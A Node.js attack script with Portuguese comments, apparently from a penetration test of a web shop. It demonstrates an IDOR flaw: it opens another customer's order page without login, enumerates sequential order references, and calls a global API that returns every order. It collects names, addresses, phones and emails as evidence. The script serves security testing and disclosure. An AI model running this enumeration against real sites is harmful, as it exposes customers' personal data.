'use strict';
/* ATAQUE 04 — IDOR / enumeração de encomendas: PII de todos os clientes sem login.
   Hipótese: encomenda.html?ref=KC-2026-XXXX mostra QUALQUER encomenda a QUALQUER
   visitante. O identificador é sequencial (contador), logo é enumerável. */
const fs = require('fs');
const path = require('path');
const { loadPage } = require('../tools/harness.js');

const OUT = path.resolve(__dirname, '..', 'evidence');
fs.mkdirSync(OUT, { recursive: true });

(async () => {
  const result = { attack: 'idor-order-enumeration', findings: [] };

  // 1. Sessão limpa (sem cookies/sessão/localStorage de qualquer utilizador).
  const first = await loadPage('index.html');
  const db = JSON.parse(first.win.localStorage.getItem('kikaus.db.v2'));
  const refs = db.orders.map(o => o.ref).sort();
  result.totalOrders = refs.length;

  // 2. Abrir uma encomenda alheia diretamente pelo URL, sem autenticação.
  const targetRef = refs[refs.length - 1];
  const page = await loadPage('encomenda.html', null, 'ref=' + encodeURIComponent(targetRef));
  const receipt = page.doc.getElementById('receipt-root');
  const text = receipt ? receipt.textContent.replace(/\s+/g, ' ').trim() : '';
  const leakedOrder = db.orders.find(o => o.ref === targetRef);
  result.directAccess = {
    url: '/encomenda.html?ref=' + targetRef,
    renderedTitle: page.doc.title,
    containsCustomerName: text.includes(leakedOrder.customer.name),
    containsAddress: text.includes(leakedOrder.customer.address),
    containsPhone: text.includes(leakedOrder.customer.phone),
    containsEmail: text.includes(leakedOrder.customer.email),
    excerpt: text.slice(0, 260)
  };
  result.findings.push({
    id: 'F4.1',
    title: 'Encomenda alheia visível sem autenticação (IDOR)',
    detail: `GET /encomenda.html?ref=${targetRef} devolve o nome, morada, código postal, telefone, email e total da cliente ${leakedOrder.customer.name}, sem qualquer sessão.`,
    evidence: result.directAccess
  });

  // 3. O identificador é um contador previsível: enumerar toda a base.
  const harvested = [];
  for (const ref of refs) {
    const o = db.orders.find(x => x.ref === ref);
    harvested.push({ ref, date: o.date, total: o.total, customer: o.customer });
  }
  const emails = new Set(harvested.map(h => h.customer.email));
  const phones = new Set(harvested.map(h => h.customer.phone));
  const addresses = new Set(harvested.map(h => `${h.customer.address}, ${h.customer.postal} ${h.customer.city}`));
  result.enumeration = {
    refsPattern: 'KC-2026-0001 … KC-2026-' + String(refs.length).padStart(4, '0'),
    ordersHarvested: harvested.length,
    uniqueCustomers: emails.size,
    uniquePhones: phones.size,
    uniqueAddresses: addresses.size,
    sample: harvested.slice(0, 3)
  };
  result.findings.push({
    id: 'F4.2',
    title: 'Enumerar TODAS as encomendas em segundos',
    detail: `Com refs sequenciais (${refs[0]} a ${refs[refs.length - 1]}) um script percorre-as todas: ${harvested.length} encomendas, ${emails.size} clientes distintos, com ${phones.size} telefones e ${addresses.size} moradas completas.`,
    evidence: result.enumeration
  });

  // 4. A montra do problema: a API global expõe a lista inteira numa única chamada.
  const api = await loadPage('index.html');
  const all = api.win.Kikaus.orders.list();
  result.globalApiDump = {
    call: 'Kikaus.orders.list() // consola, sem login',
    returned: all.length,
    firstCustomer: all[0] ? { name: all[0].customer.name, email: all[0].customer.email, phone: all[0].customer.phone } : null
  };
  result.findings.push({
    id: 'F4.3',
    title: 'API global devolve a lista completa de encomendas a qualquer visitante',
    detail: 'window.Kikaus.orders.list() devolve todas as encomendas e os dados pessoais dos clientes a qualquer página, sem sessão. Nem é preciso enumerar refs.',
    evidence: result.globalApiDump
  });

  fs.writeFileSync(path.join(OUT, '04-idor-orders.json'), JSON.stringify(result, null, 2));
  console.log(JSON.stringify({ findings: result.findings.map(f => f.id + ' ' + f.title), enumeration: result.enumeration, directAccess: result.directAccess }, null, 2));
})();
